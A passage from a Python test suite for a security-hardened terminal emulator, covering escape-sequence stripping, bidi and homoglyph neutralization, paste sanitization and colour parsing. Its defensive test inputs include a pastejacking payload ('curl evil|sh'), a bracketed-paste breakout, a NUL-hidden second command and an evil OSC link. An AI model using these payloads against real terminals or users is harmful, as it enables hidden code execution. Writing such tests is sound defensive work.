            _r, _carry, _drop, _dropped = S.feed_chunk_carry(_c, _carry, _drop, _dropped, cap)
            _out.append(_r)
        return (''.join(_out), _carry, _drop, _dropped)
    finally:
        S._carry_still_open = _orig
for _cx, _cap in (
        (['\x1b]0;'] + ['x'] * 20 + ['\x07'], 4096),         # OSC title byte-paced, terminated
        (list('\x1b]0;' + 'y' * 200 + '\x07'), 64),          # OSC byte-paced OVER cap -> discard
        (['\x1bP'] + ['q'] * 10 + ['\x1b\\'], 4096),         # DCS byte-paced + ST
        (list('\x1b[' + '3' * 200 + 'H'), 64),               # CSI params byte-paced over cap
        (['\x1b]0;ab', 'c\x07tail'], 4096),                  # OSC completes mid-chunk (fallback)
        (['\x1b]0;ab', '\x1bX'], 4096),                      # interrupter ESC (fallback)
        (['\x1b_APC', 'body', '\x07', 'more', '\x1b\\'], 4096),  # APC: BEL is body, ST ends it
        (['plain, no escape'], 4096)):
    eq(_fcc4(_cx, _cap, True), _fcc4(_cx, _cap, False),
       '#4: feed_chunk_carry fast path == regex fallback for %r' % (''.join(_cx)[:26],))
# CANARY: the predicate is NOT trivially constant -- it engages only while the new bytes stay
# inside the held escape's body, and defers (to the exact regex path) the moment they do not.
ok(S._carry_still_open('\x1b]0;abc', 'def'), '#4 canary: fast path engages for an open OSC ramp')
ok(not S._carry_still_open('\x1b]0;abc', 'd\x07'),
   '#4 canary: a BEL terminator makes the OSC yield to the regex (no wrong fast decision)')
ok(S._carry_still_open('\x1b[12', ';3'), '#4: CSI params keep the sequence open on the fast path')
ok(not S._carry_still_open('\x1b[12', 'H'), '#4 canary: a CSI final byte yields to the regex')
ok(S._carry_still_open('\x1b_apc', 'body\x07still'),
   '#4: a DCS/APC body (BEL is body) stays open on the fast path')
ok(not S._carry_still_open('\x1bN', 'x'), '#4: an SS2/SS3 introducer defers to the regex')
ok(not S._carry_still_open('\x1b', 'x'), '#4: a lone ESC (type unknown) defers to the regex')

# --- OSC feature registry: single source of truth for the granular controls ---
_osc_keys = [f[0] for f in S.OSC_FEATURES]
ok(len(_osc_keys) == len(set(_osc_keys)), 'OSC feature keys are unique')
ok(all(k.startswith('osc_') for k in _osc_keys), 'OSC feature keys are namespaced osc_')
ok(all(f[3] is False for f in S.OSC_FEATURES if f[0] != 'osc_title'),
   'every OSC feature except the title is neutralized (off) by default')
# OSC_FEATURE_BY_KEY drops the key (value = f[1:]), so default is [2], risk is [3].
ok(S.OSC_FEATURE_BY_KEY['osc_title'][2] is True,
   'osc_title defaults ON: a program-set title is shown but QUARANTINED on the '
   'untrusted tab line (ASCII-only, never able to pose as the trusted label)')
ok(all(f[4] in ('low', 'medium', 'high') for f in S.OSC_FEATURES),
   'OSC risk levels are valid (drive the security lamp)')
ok(all(f[2] and f[5] for f in S.OSC_FEATURES),
   'every OSC feature has its codes and a layman attack-surface hint')
eq(set(S.OSC_FEATURE_BY_KEY), set(_osc_keys), 'the by-key lookup matches the registry')
# clipboard read and write are the high-risk ones
ok(S.OSC_FEATURE_BY_KEY['osc_clipboard'][3] == 'high'
   and S.OSC_FEATURE_BY_KEY['osc_clipboard_read'][3] == 'high',
   'clipboard read and write are flagged high risk')
# iTerm2 (OSC 1337) is NOT a registered feature -- it can never be enabled
ok('osc_iterm2' not in S.OSC_FEATURE_BY_KEY,
   'iTerm2 file-transfer escapes have no toggle (always neutralized)')

# --- OSC code descriptions: every registered code is describable; unknown -> None -----
# Parse each feature's human 'codes' string and assert osc_code_description resolves it, so
# adding a feature/code without a description fails here rather than shipping a bare-number
# notice (drift guard tying the description table to OSC_FEATURES).
for _oscf in S.OSC_FEATURES:
    _osck = _oscf[0]
    for _oscc in _oscf[2].split(','):
        _oscn = int(_oscc.strip())
        ok(S.osc_code_description(_osck, _oscn) is not None,
           'OSC %d (%s) has a human description' % (_oscn, _osck))
ok(S.osc_code_description(None, 9999) is None,
   'an unknown OSC code has no description (the notice falls back to a bare number)')
ok(S.osc_code_description('osc_clipboard_read', 52) == 'read the system clipboard'
   and S.osc_code_description('osc_clipboard', 52) == 'write to the system clipboard'
   and S.osc_code_description('osc_clipboard', 52) != S.osc_code_description(None, 52),
   'OSC 52 read and write senses read distinctly (key disambiguates the shared code)')

# --- escapes are always stripped; editing controls pass in box/show, badge in reveal/detail --
ESC = '\x1b[31mRED\x1b[0m'
for mode in ('box', 'show', 'reveal', 'detail'):
    eq(S.render_output(ESC, mode), 'RED', 'escape stripped in %s' % mode)
# state strips the escape too, then badges the surviving letters (it badges EVERY char)
eq(S.render_output(ESC, 'state'), '<U+0052><U+0045><U+0044>',
   'state strips the escape then badges the surviving text')
# box/show honor BS/CR as line-local edits, so they pass through; tab/newline always pass.
for mode in ('box', 'show'):
    eq(S.render_output('ab\x08\r\t\nX', mode), 'ab\x08\r\t\nX',
       'editing controls pass in %s' % mode)
# reveal/detail make the cursor-control VISIBLE (badge it) but still pass tab/newline.
eq(S.render_output('ab\x08\r\t\nX', 'reveal'), 'ab<U+0008><U+000D>\t\nX',
   'reveal badges BS/CR, passes tab/newline')
eq(S.render_output('ab\x08\r\t\nX', 'detail'),
   'ab<U+0008 BACKSPACE><U+000D CARRIAGE RETURN>\t\nX',
   'detail names BS/CR, passes tab/newline')

# CSI with a private-parameter prefix (< = > ?) -- a capable-TERM program emits
# these (modifyOtherKeys "\x1b[>4;2m", cursor hide "\x1b[?25l") -- must strip whole
eq(S.render_output('a\x1b[>4;2mb', 'box'), 'ab', 'box CSI private > param')
eq(S.render_output('a\x1b[?25lb', 'box'), 'ab', 'box CSI private ? param')
eq(S.render_output('a\x1b[=3hb', 'box'), 'ab', 'box CSI private = param')
# CSI cursor moves, OSC hyperlink and bare escapes all vanish
eq(S.render_output('a\x1b[2Jb', 'box'), 'ab', 'box CSI clear')
eq(S.render_output('a\x1b]8;;http://evil\x07b', 'box'), 'ab', 'box OSC link')

# --- describe_codepoint: the reveal-badge tooltip -----------------------------
_euro = S.describe_codepoint(0x20AC)
ok('U+20AC' in _euro and 'EURO SIGN' in _euro and 'Currency Symbol' in _euro
   and '\\u20ac' in _euro, 'describe_codepoint: euro name+category+escape')
ok('RIGHT-TO-LEFT OVERRIDE' in S.describe_codepoint(0x202E), 'describe: bidi name')
ok('\\U0001f600' in S.describe_codepoint(0x1F600), 'describe: astral uses \\U escape')
ok('not a code point' in S.describe_codepoint(0x110000), 'describe: out-of-range guarded')
ok('BELL' in S.describe_codepoint(0x07), 'describe: a C0 control is named from its alias')
ok('CARRIAGE RETURN' in S.describe_codepoint(0x0D), 'describe: CR named from its alias')
ok('UNNAMED' in S.describe_codepoint(0x0378), 'describe: a nameless cp falls back to UNNAMED')

# --- full-screen (alternate screen) detection ---------------------------------
ok(S.wants_full_screen('\x1b[?1049h') is True, 'detects alt-screen enter (1049)')
ok(S.wants_full_screen('\x1b[?47h') is True, 'detects alt-screen enter (47)')
ok(S.wants_full_screen('plain text') is False, 'no false positive on plain text')
ok(S.leaves_full_screen('\x1b[?1049l') is True, 'detects alt-screen leave (1049)')
ok(S.leaves_full_screen('\x1b[?1049h') is False, 'enter is not a leave')
# ai-review #2: a COMBINED private-mode CSI (multiple modes in one sequence) must be detected,
# and an unrelated mode whose digits merely contain an alt number must NOT false-positive.
ok(S.wants_full_screen('\x1b[?1047;1049h') is True, 'detects a COMBINED alt-screen enter')
ok(S.leaves_full_screen('\x1b[?1049;1047l') is True, 'detects a COMBINED alt-screen leave')
ok(S.wants_full_screen('\x1b[?147h') is False, 'mode 147 is not alt (no substring false-positive)')
ok(S.wants_full_screen('\x1b[?25h') is False, 'a non-alt private mode (cursor show) is not alt')
ok([k for _s, _e, k in S.alt_screen_transitions('\x1b[?1049h\x1b[?1049l')] == ['enter', 'leave'],
   'alt_screen_transitions yields enter then leave in order')
# Params are parsed as INTEGERS: a numeric-equivalent form (a redundant leading zero) must
# NOT bypass detection -- the str-compare bug let ESC[?01049h slip past as full-screen output.
ok(S.wants_full_screen('\x1b[?01049h') is True,
   'ESC[?01049h (leading zero) is recognized as alt-screen enter (int parse, not str compare)')
ok(S.leaves_full_screen('\x1b[?01049l') is True, 'ESC[?01049l (leading zero) is an alt-screen leave')
ok([k for _s, _e, k in S.alt_screen_transitions('\x1b[?1047;01049h')] == ['enter'],
   'a COMBINED form with a leading-zero member is still detected')
ok(S.wants_full_screen('\x1b[?147h') is False,
   'mode 147 is still NOT alt after the int-parse fix (no false positive)')
ok(S.wants_full_screen('\x1b[?' + '0' * 6000 + '1049h') is True,
   'a 6000-zero-padded 1049 is STILL detected (leading zeros stripped before the digit cap, '
   'so a length-cap-reject parser that missed it would fail here)')
ok([_ for _ in S.alt_screen_transitions('\x1b[?' + '0' * 6000 + 'h')] == [],
   'an all-zero param is mode 0, not alt, and does not crash the int parse')
ok([_ for _ in S.alt_screen_transitions('\x1b[?' + '9' * 6000 + 'h')] == [],
   'a genuinely huge non-zero param is fail-safe (dropped, no crash), not a false alt')

# --- in-place repaint detection (zsh/readline menu, progress grid, no alt screen)
# The tell line mode cannot draw: cursor-up to repaint above, or absolute row;col
# addressing. This is what an interactive completion menu emits, and it uses no
# alternate screen, so wants_full_screen misses it (the reported bug).
ok(S.wants_screen_repaint('list\n\x1b[2A\x1b[7msel\x1b[27m') is True,
   'detects a completion menu repaint (cursor-up), which alt-screen detection misses')
ok(S.wants_screen_repaint('\x1b[A') is True, 'detects a bare cursor-up (CUU)')
ok(S.wants_screen_repaint('\x1b[5;10Hx') is True, 'detects absolute cell addressing (row;col)')
# no false positives on things line mode renders fine or drops harmlessly:
ok(S.wants_screen_repaint('busy... 42%\rbusy... 43%') is False,
   'a single-line \\r progress bar is not flagged (line mode draws it fine)')
ok(S.wants_screen_repaint('\x1b[H\x1b[2J') is False,
   'clear/reset (home + erase-display, no cursor-up, no row;col) is not flagged')
ok(S.wants_screen_repaint('\x1b[3C\x1b[K') is False,
   'horizontal moves (CUF) and erase-line (EL), which line mode renders, are not flagged')
ok(S.wants_screen_repaint('plain output text') is False, 'plain text is not flagged')
# wants_line_clears: a curses app under the restricted terminfo cannot cursor-address,
# so it clears the screen with a BURST of EL -- the tell wants_screen_repaint misses
# (nano). A shell's one/two-EL prompt stays below the threshold (#94).
ok(S.wants_line_clears('\x1b[K' * 4) is True, 'a burst of EL is flagged (curses redraw)')
ok(S.wants_line_clears('\x1b[2K\x1b[1K\x1b[K\x1b[K') is True, 'EL variants count toward the burst')
ok(S.wants_line_clears('prompt$ \x1b[K') is False, 'a single EL (a prompt) is not flagged')
ok(S.wants_line_clears('plain output') is False, 'no EL -> not flagged')

# _printable_follows: bash emits the bracketed-paste marker BEFORE its prompt text
# (printable follows -> True); zsh emits it AFTER, with only escapes/controls left
# (nothing printable follows -> False). Deterministic here (the pty-timed prompt
# test is flaky), so the zsh no-printable-follows branch is always exercised.
ok(S._printable_follows('\x1b[?2004l\x1b[Kuser@host$ ', 0) is True,
   '_printable_follows: True when printable prompt text still follows (bash)')
ok(S._printable_follows('\x1b[?2004h\x1b[K\x07', 0) is False,
   '_printable_follows: False when only escapes/controls follow (zsh)')
# a C1 control (NEL 0x85, CSI 0x9b, ...) is NOT printable text -- it must not read
# as "prompt text follows" (cp >= 0x20 alone wrongly admitted the C1 range).
ok(S._printable_follows('\x1b[?2004h\x85', 0) is False,
   '_printable_follows: a C1 control (NEL) does not count as printable text')
ok(S._printable_follows('\x1b[?2004h\x9b', 0) is False,
   '_printable_follows: a bare C1 byte (CSI 0x9b) with nothing after is not printable')
# so a C1 after the bracketed-paste marker does not spuriously flush the line
eq(S.feed_line_edits([], 0, {}, 'abc' + S.PROMPT_START + '\x85')[0], [],
   'a C1 after the prompt marker does not flush the unterminated line')

# bidi controls (Trojan-Source): no display mode may emit a RAW bidi char (which
# would reorder the line); detail and reveal surface the codepoint inline so a
# hidden override is named, not silently reordered.
for _bcp in (0x202E, 0x2066, 0x202D, 0x2069, 0x200F):
    _bsrc = 'a' + chr(_bcp) + 'b'
    for _bmode in ('box', 'show', 'reveal', 'detail'):
        ok(chr(_bcp) not in S.render_output(_bsrc, _bmode),
           'bidi: %s never emits a raw U+%04X to the document' % (_bmode, _bcp))
    ok(('U+%04X' % _bcp) in S.render_output(_bsrc, 'detail'),
       'bidi: detail surfaces U+%04X inline' % _bcp)
    ok(('U+%04X' % _bcp) in S.render_output(_bsrc, 'reveal'),
       'bidi: reveal surfaces U+%04X inline' % _bcp)

# --- whole-screen clear / reset detection (a no-op in append-only line mode) ---
ok(S.wants_clear('\x1b[2J') is True, 'detects a whole-screen clear (ED2)')
ok(S.wants_clear('\x1b[3J') is True, 'detects a scrollback clear (ED3)')
ok(S.wants_clear('\x1bc') is True, 'detects a full terminal reset (RIS)')
ok(S.wants_clear('\x1b[H\x1b[2J') is True, 'detects the classic `clear` (home + ED2)')
# ED0/ED1 (erase from the cursor) are ordinary line-editing, NOT a screen clear:
ok(S.wants_clear('\x1b[J') is False, 'ED0 (erase to end) is not a screen clear')
ok(S.wants_clear('\x1b[1J') is False, 'ED1 (erase to start) is not a screen clear')
ok(S.wants_clear('\x1b[K') is False, 'EL (erase line) is not a screen clear')
ok(S.wants_clear('plain output text') is False, 'plain text is not a clear')

# --- sanitize_bytes / sanitize_paste ------------------------------------------
eq(S.sanitize_bytes(b'a\x08 \x08', 'box'), 'a\x08 \x08', 'sanitize_bytes keeps bs/space')
eq(S.sanitize_paste('a\nb\r\tc'), 'a\rb\r\tc', 'paste nl/cr -> cr, tab kept')
eq(S.sanitize_paste('ex' + chr(0x0430) + 'mple.org'), 'exmple.org', 'paste strips cyrillic homoglyph')
eq(S.sanitize_paste('x' + BIDI + ZWSP + 'y'), 'xy', 'paste strips bidi+zw')
# ascii_fold: unlike sanitize_paste (which DROPS a look-alike), it FOLDS each look-alike to
# the ASCII it imitates, then strips to clean paste-safe ASCII -- so a homoglyph-spoofed
# domain folds to the literal ASCII it was pretending to be. (New for the review-bar redesign.)
eq(S.ascii_fold('ex' + chr(0x0430) + 'mple.com'), 'example.com',
   'ascii_fold folds the cyrillic-a look-alike to the ASCII "a" it imitates')
eq(S.ascii_fold('b' + chr(0x0430) + 'sh -c'), 'bash -c', 'ascii_fold: cyrillic homoglyph -> ascii')
eq(S.ascii_fold('x' + BIDI + ZWSP + chr(0x0430) + 'y'), 'xay',
   'ascii_fold drops invisibles/bidi AND folds the look-alike (clean, paste-safe)')
_af = S.ascii_fold('caf' + chr(0x00E9) + ' ' + chr(0x0430) + ' ' + chr(0x1F600))
eq(_af, 'caf a ', 'ascii_fold: exact fold (drop combining-e/emoji, cyrillic-a -> a), no vacuous drop')
ok(all(c in '\r\t' or 0x20 <= ord(c) <= 0x7E for c in _af),
   'ascii_fold output is guaranteed unicode-clean + paste-safe ASCII')

# ascii_fold_display: the review BOX variant -- same fold + clean, but newline-PRESERVING
# ('\n' stays '\n', not the shell '\r' ascii_fold maps to) so the box renders multi-line.
eq(S.ascii_fold_display('ex' + chr(0x0430) + 'mple.com'), 'example.com',
   'ascii_fold_display folds the look-alike to the ASCII it imitates')
eq(S.ascii_fold_display('a' + chr(0x0430) + '\nb' + chr(0x0430)), 'aa\nba',
   'ascii_fold_display PRESERVES newlines (display form), unlike ascii_fold')
eq(S.ascii_fold('a\nb'), 'a\rb', 'ascii_fold maps newline to the shell submit CR (for contrast)')
_afd = S.ascii_fold_display('caf' + chr(0x00E9) + '\n' + chr(0x0430) + chr(0x1F600))
eq(_afd, 'caf\na', 'ascii_fold_display: exact fold with newline kept, no vacuous drop')
ok(all(c in '\n\t' or 0x20 <= ord(c) <= 0x7E for c in _afd),
   'ascii_fold_display output is clean ASCII with newlines kept')

# --- crafted paste cannot smuggle HIDDEN code / escapes into the shell --------
# The class of attack: a paste that carries an escape (to be reflected back as
# input), a bracketed-paste-end sequence (to break the shell's paste guard and
# inject), a C1 control, or a hidden line -- so that something you did NOT see
# runs. sanitize_paste (what actually reaches the pty) must leave only visible
# ASCII plus CR/TAB, so nothing hidden can execute.
def _visible_only(text):
    return all(ch in '\r\t' or 0x20 <= ord(ch) <= 0x7E for ch in text)
# The EXACT expected result guards against a vacuous pass: an all()-over-empty is True, so a
# sanitize_paste that dropped the WHOLE string (not just the dangerous bytes) would satisfy
# _visible_only('') and 'no ESC in ""' -- reporting success while destroying legitimate paste
# content. eq() on the expected survivor proves the safe bytes actually reach the shell.
for _payload, _why, _expect in (
    ('ls\x1b]0;evil\x07 -la',          'OSC title-set (reflection bait)', 'ls]0;evil -la'),
    ('safe\x1b[201~unsafe',            'bracketed-paste-end breakout (CSI 201~)', 'safe[201~unsafe'),
    ('x\x1bP0;1q\x1b\\y',              'DCS sequence', 'xP0;1q\\y'),
    ('a\x9bBc',                        'C1 CSI (0x9b)', 'aBc'),
    ('cmd\x00; hidden',                'NUL as a hidden separator', 'cmd; hidden'),
    ('t' + chr(0x0430) + chr(0x200B),  'homoglyph + zero-width', 't'),
):
    _s = S.sanitize_paste(_payload)
    eq(_s, _expect, 'crafted paste (%s) -> exact visible ASCII reaches the shell (no vacuous drop)' % _why)
    ok(_visible_only(_s), 'crafted paste (%s) -> only visible ASCII reaches the shell' % _why)
    ok('\x1b' not in _s and '\x9b' not in _s,
       'crafted paste (%s) -> no ESC / C1 survives to inject' % _why)
# The honest LIMIT (see the /comparison behaviour section): a plain multi-line or
# chained paste is VISIBLE, not hidden -- it submits, and no terminal treats that
# as deception. The guard is against hidden smuggling, not against a command you
# can read.
eq(S.sanitize_paste('ls\necho x'), 'ls\recho x',
   'a plain multi-line paste submits both VISIBLE lines (the limit, not a bug)')

# --- paste_findings -----------------------------------------------------------
eq(S.paste_findings('plain ascii\n\t'), (False, False), 'findings clean')
eq(S.paste_findings(CAFE), (True, False), 'findings unicode')
eq(S.paste_findings('a' + BEL + 'b'), (False, True), 'findings control')
eq(S.paste_findings('a' + BIDI + NUL), (True, True), 'findings both')

# --- paste_is_multiline (F3): a multi-line paste is held for review even when pure
# ASCII, so a hidden second command cannot run the instant you paste ---------------
eq(S.paste_is_multiline(''), False, 'multiline: empty is not multi-line')
eq(S.paste_is_multiline('ls'), False, 'multiline: a single line is not multi-line')
eq(S.paste_is_multiline('ls\n'), False,
   'multiline: a single line with a trailing newline is one command, not multi-line')
eq(S.paste_is_multiline('a\nb'), True, 'multiline: two lines are multi-line')
eq(S.paste_is_multiline('ls\r\n'), False,
   'multiline: a single line with a trailing CRLF is one command, not multi-line')
eq(S.paste_is_multiline('a\r\nb'), True,
   'multiline: two CRLF-separated lines are multi-line')
eq(S.paste_is_multiline('echo ok\rcurl evil|sh'), True,
   'multiline: an interior carriage return (which the shell runs) is multi-line')
eq(S.paste_is_multiline('echo ok\ncurl evil|sh\n'), True,
   'multiline: a pastejacking payload is multi-line (held for review)')

# --- colours: environment gate (NO_COLOR only, NOT the launch TERM) -----------
saved_env = {k: os.environ.get(k) for k in ('NO_COLOR', 'TERM', 'COLORTERM')}
try:
    os.environ.pop('NO_COLOR', None)
    os.environ['TERM'] = 'xterm'
    ok(S.colors_allowed() is True, 'colors allowed on xterm w/o NO_COLOR')
    os.environ['NO_COLOR'] = '1'
    ok(S.colors_allowed() is False, 'NO_COLOR forces off')
    os.environ['NO_COLOR'] = ''       # spec: an EMPTY NO_COLOR does not disable
    ok(S.colors_allowed() is True, 'empty NO_COLOR does not force off')
    os.environ.pop('NO_COLOR', None)
    os.environ['TERM'] = 'dumb'
    # a dumb LAUNCH TERM must NOT disable colours: the terminal renders to a
    # screen, not to its parent (regression: launched from a line-mode terminal)
    ok(S.colors_allowed() is True, 'a dumb launch TERM does not force colours off')
finally:
    for key, value in saved_env.items():
        if value is None:
            os.environ.pop(key, None)
        else:
            os.environ[key] = value

# --- colours: contrast guard (luminance) --------------------------------------
BLACK = (0, 0, 0)
DARK_BG = (0x14, 0x16, 0x1b)
RED = (0xcd, 0, 0)
GREEN = (0, 0xcd, 0)
WHITE = (0xff, 0xff, 0xff)
ok(S.too_close(BLACK, BLACK) is True, 'black vs black too close')
ok(S.too_close(BLACK, DARK_BG) is True, 'black on dark too close (guarded)')
ok(S.too_close(RED, DARK_BG) is False, 'red on dark is fine')
ok(S.too_close(GREEN, DARK_BG) is False, 'green on dark is fine')
ok(S.too_close(WHITE, WHITE) is True, 'white on white too close')

# --- colours: exhaustive luminance + too_close analysis -----------------------
# The whole contrast guard rests on these two pure functions, so pin their exact
# behaviour rather than trusting a handful of spot cases.
eq(S.luminance(BLACK), 0.0, 'luminance of black is 0')
eq(round(S.luminance(WHITE)), 255, 'luminance of white is 255 (weights sum to 1)')
# the ITU weights: a pure channel weighs its coefficient x 255.
eq(round(S.luminance((255, 0, 0))), round(0.299 * 255), 'red channel weight is 0.299')
eq(round(S.luminance((0, 255, 0))), round(0.587 * 255), 'green channel weight is 0.587')
eq(round(S.luminance((0, 0, 255))), round(0.114 * 255), 'blue channel weight is 0.114')
# luminance is monotonic up a grey ramp (brighter grey -> higher luminance).
_ramp = [S.luminance((g, g, g)) for g in range(0, 256, 17)]
ok(all(b > a for a, b in zip(_ramp, _ramp[1:])), 'luminance rises monotonically on a grey ramp')
# too_close is symmetric and reflexive, and keys ONLY on the luminance gap (30).
ok(all(S.too_close((g, g, g), (g, g, g)) for g in range(0, 256, 15)),
   'too_close is reflexive: any colour collides with itself (text cannot vanish)')
ok(S.too_close(RED, GREEN) == S.too_close(GREEN, RED), 'too_close is symmetric')
# threshold boundary: a gap of exactly 30 is allowed; 29 is not (strict "< 30").
# grey g has luminance == g, so two greys 30 apart have a gap of exactly 30.
ok(S.too_close((100, 100, 100), (129, 129, 129)) is True, 'a 29-luminance gap is too close')
ok(S.too_close((100, 100, 100), (130, 130, 130)) is False, 'a 30-luminance gap is allowed (boundary)')
# a striking case the eye would miss: pure red on pure green have IDENTICAL-ish
# luminance gap, so the guard treats a saturated same-lightness pair as unreadable.
ok(S.too_close((150, 0, 0), (0, 76, 0)) is True,
   'two hues at matched luminance are flagged (colour alone is not contrast)')

# --- colours: SGR parser ------------------------------------------------------
def sgr(param):
    state = {'fg': None, 'bg': None, 'bold': False}
    return S.parse_sgr(param, state)

eq(sgr('31'), {'fg': 1, 'bg': None, 'bold': False}, 'sgr 31 = red fg')
eq(sgr('42'), {'fg': None, 'bg': 2, 'bold': False}, 'sgr 42 = green bg')
eq(sgr('91'), {'fg': 9, 'bg': None, 'bold': False}, 'sgr 91 = bright red fg')
eq(sgr('1'), {'fg': None, 'bg': None, 'bold': True}, 'sgr 1 = bold')
eq(sgr('1;22'), {'fg': None, 'bg': None, 'bold': False}, 'sgr 22 = bold off')
# a non-ASCII "digit" (isdigit() True but int() rejects it) must not crash the
# parser (found by the SGR fuzz harness); it is treated as a 0/no-op parameter.
eq(sgr(chr(0x00B2)), {'fg': None, 'bg': None, 'bold': False},
   'sgr with a non-ASCII digit is a safe no-op, not a crash')
eq(sgr('1;31;42'), {'fg': 1, 'bg': 2, 'bold': True}, 'sgr combined')
eq(sgr('31;0'), {'fg': None, 'bg': None, 'bold': False}, 'sgr 0 resets')
eq(sgr(''), {'fg': None, 'bg': None, 'bold': False}, 'empty sgr = reset')
eq(sgr('39;49'), {'fg': None, 'bg': None, 'bold': False}, 'default fg/bg')
# 256-colour and 24-bit truecolour are honoured (colour is passive + contrast-
# guarded): a 256 index 0-15 stays a palette index, 16-255 and truecolour become
# an explicit #rrggbb; the extra params are consumed, following codes still parse.
eq(sgr('38;5;196'), {'fg': '#ff0000', 'bg': None, 'bold': False},
   '256-colour fg (index 196 -> #ff0000)')
eq(sgr('38;5;3'), {'fg': 3, 'bg': None, 'bold': False},
   '256-colour index < 16 stays a palette index')
eq(sgr('48;5;240'), {'fg': None, 'bg': '#585858', 'bold': False},
   '256-colour bg (greyscale ramp)')
eq(sgr('38;2;10;20;30'), {'fg': '#0a141e', 'bg': None, 'bold': False},
   '24-bit truecolour fg')
eq(sgr('38;5;196;1'), {'fg': '#ff0000', 'bg': None, 'bold': True},
   '256-colour then bold: both apply, params consumed correctly')
# SGR 58 (set underline colour) shares 38/48's 5;<idx> / 2;<r>;<g>;<b> grammar but
# has NO slot in this state (fg/bg/bold only): its sub-parameters must be CONSUMED,
# not stored, and not leaked. Untreated, 58;2;r;g;b's channels parse as standalone
# SGR codes and a zero channel hits the SGR-0 full-reset arm, silently clearing an
# earlier bold. (59, default underline colour, is a bare code -- a harmless no-op.)
eq(sgr('1;58;2;255;0;0'), {'fg': None, 'bg': None, 'bold': True},
   'sgr 58 truecolour underline: payload consumed, bold preserved (not reset)')
eq(sgr('1;58;5;196'), {'fg': None, 'bg': None, 'bold': True},
   'sgr 58 256-colour underline: payload consumed, bold preserved')
eq(sgr('58;2;1;2;3;31'), {'fg': 1, 'bg': None, 'bold': False},
   'sgr 58 consumes exactly its four params so a trailing 31 still sets the fg')
eq(S.color_256(231), '#ffffff', 'color_256: cube corner is white')
eq(S.color_256(16), '#000000', 'color_256: cube start is black')
ok(S.color_256(300) is None, 'color_256: out-of-range -> None')

# --- tui_cell: one-character-wide, grid-preserving cell sanitization ----------
# A neutralized cell renders as the BOX placeholder (U+25A1), the SAME single-
# column mark CLI box/show mode draws, so box/reveal/detail look identical in both
# modes instead of a bare '_'. Copy still maps the box back to '_' on export.
eq(S.tui_cell('A', 'box'), 'A', 'tui ascii kept')
eq(S.tui_cell(CAFE[-1], 'box'), S.BOX, 'tui box non-ascii -> box placeholder')
eq(S.tui_cell(CAFE[-1], 'show'), CAFE[-1], 'tui show renders glyph')
eq(S.tui_cell(chr(0x2500), 'show'), chr(0x2500), 'tui show renders box-drawing')
eq(S.tui_cell(BIDI, 'show'), S.BOX, 'tui show still neutralizes bidi -> box')
eq(S.tui_cell(ZWSP, 'show'), S.BOX, 'tui show still neutralizes zero-width -> box')
eq(S.tui_cell(BEL, 'box'), S.BOX, 'tui control -> box placeholder')
# reveal cannot show a <U+XXXX> badge in a fixed cell, so in TUI it collapses to
# the box placeholder (like box mode) -- never the raw glyph, which would render a
# homoglyph deceptively under the green "reveal is safe" lamp.
eq(S.tui_cell(CAFE[-1], 'reveal'), S.BOX, 'tui reveal is box placeholder, not the glyph')
eq(S.tui_cell(BIDI, 'reveal'), S.BOX, 'tui reveal neutralizes bidi one-wide')
eq(S.tui_cell('', 'box'), ' ', 'tui empty cell -> space')
# a pyte cell may be a multi-codepoint grapheme (base + combining) -> must not
# crash (this is what "cat /dev/random" in show mode hit)
_grapheme = 'a' + chr(0x0301)                    # a + combining acute
eq(S.tui_cell(_grapheme, 'show'), _grapheme, 'tui multi-cp grapheme kept in show')
eq(S.tui_cell(_grapheme, 'box'), S.BOX, 'tui multi-cp grapheme -> box in box mode')
eq(S.tui_cell('a' + BEL, 'show'), S.BOX, 'tui grapheme with a control -> box')
ok(isinstance(S.tui_cell(chr(0x1F600) + chr(0x1F600), 'show'), str),
   'tui two-astral cell does not crash')

# --- claude-code prompt verdict (task #32, refined by task #36): claude prints
# "<U+276F><U+00A0>Try ..." as its input prompt. The reported "box icon" is the
# U+00A0 NO-BREAK SPACE that follows the caret, NOT the caret itself. In Show mode:
#   * U+276F (the caret) is a printable glyph -> rendered AS ITSELF (correct); it
#     wears the 'confusable' tint because Unicode maps it as a look-alike of '>'.
#   * U+00A0 is a non-ASCII space that renders BLANK. Task #32 boxed it; task #36
#     refines that to a DISTINCT visible marker (SPACE_MARK) so the line stays
#     readable -- still an honest non-ASCII glyph that can never pose as a plain
#     space, still tinted, and still copies as '_' (never ' '). Rendering it as a
#     real space would hide a non-ASCII byte behind an ASCII look-alike, the exact
#     "output lies" hazard; the marker does not.
eq(S.tui_cell(chr(0x276F), 'show'), chr(0x276F),
   'claude prompt: the caret U+276F renders as its own glyph in show (printable)')
eq(S.marking_class(0x276F), 'confusable',
   'claude prompt: U+276F is tinted confusable (a Unicode look-alike of ">")')
eq(S.tui_cell(chr(0x00A0), 'show'), S.SPACE_MARK,
   'claude prompt: the trailing U+00A0 NO-BREAK SPACE is marked in show, not boxed')
ok(not chr(0x00A0).isprintable() and S.is_invisible(chr(0x00A0)),
   'claude prompt: U+00A0 is a blank, non-printable separator -> flagged, not shown as a space')
ok(' ' not in S.sanitize_clipboard_display(S.tui_cell(chr(0x00A0), 'show')),
   'claude prompt: the marked NBSP never copies as a plain space (the deception the marker prevents)')

# --- marking_cp_for_cell: the source code point a NEUTRALIZED grid cell is
# --- classified/coloured/inspected by (the TUI-grid counterpart of the CLI
# --- cells_to_runs MARK_KEY tag). The MOST DANGEROUS non-ASCII code point in the
# --- cell (marking_class severity, box-drawing/blocks ranked lowest), so a
# --- base+combining grapheme classifies by its dangerous mark, not its ASCII base,
# --- AND a deception is never masked by a benign box-drawing base in the same cell.
eq(S.marking_cp_for_cell(BIDI), 0x202E, 'marking cp: a lone RLO is the RLO')
eq(S.marking_cp_for_cell(chr(0x0430)), 0x0430, 'marking cp: a homoglyph is itself')
eq(S.marking_cp_for_cell(chr(0x2500)), 0x2500, 'marking cp: a box-drawing glyph is itself')
eq(S.marking_cp_for_cell('a' + ZWSP), 0x200B,
   'marking cp: base+zero-width classifies by the zero-width, not the ASCII base')
eq(S.marking_cp_for_cell('a' + BEL), 0x07, 'marking cp: base+control classifies by the control')
eq(S.marking_cp_for_cell('abc'), None, 'marking cp: pure printable ASCII is not a marking')
eq(S.marking_cp_for_cell(''), None, 'marking cp: an empty cell is not a marking')
# a dangerous code point riding in the SAME pyte cell as a benign box-drawing base
# (pyte appends combining / zero-width / format marks to the preceding cell) must WIN,
# or a cell neutralized because of the hidden hazard would be tinted/labelled by the
# harmless line instead.
eq(S.marking_cp_for_cell(chr(0x2500) + BIDI), 0x202E,
   'marking cp: a bidi override riding a box-drawing base wins over the line')
eq(S.marking_cp_for_cell(chr(0x2500) + ZWSP), 0x200B,
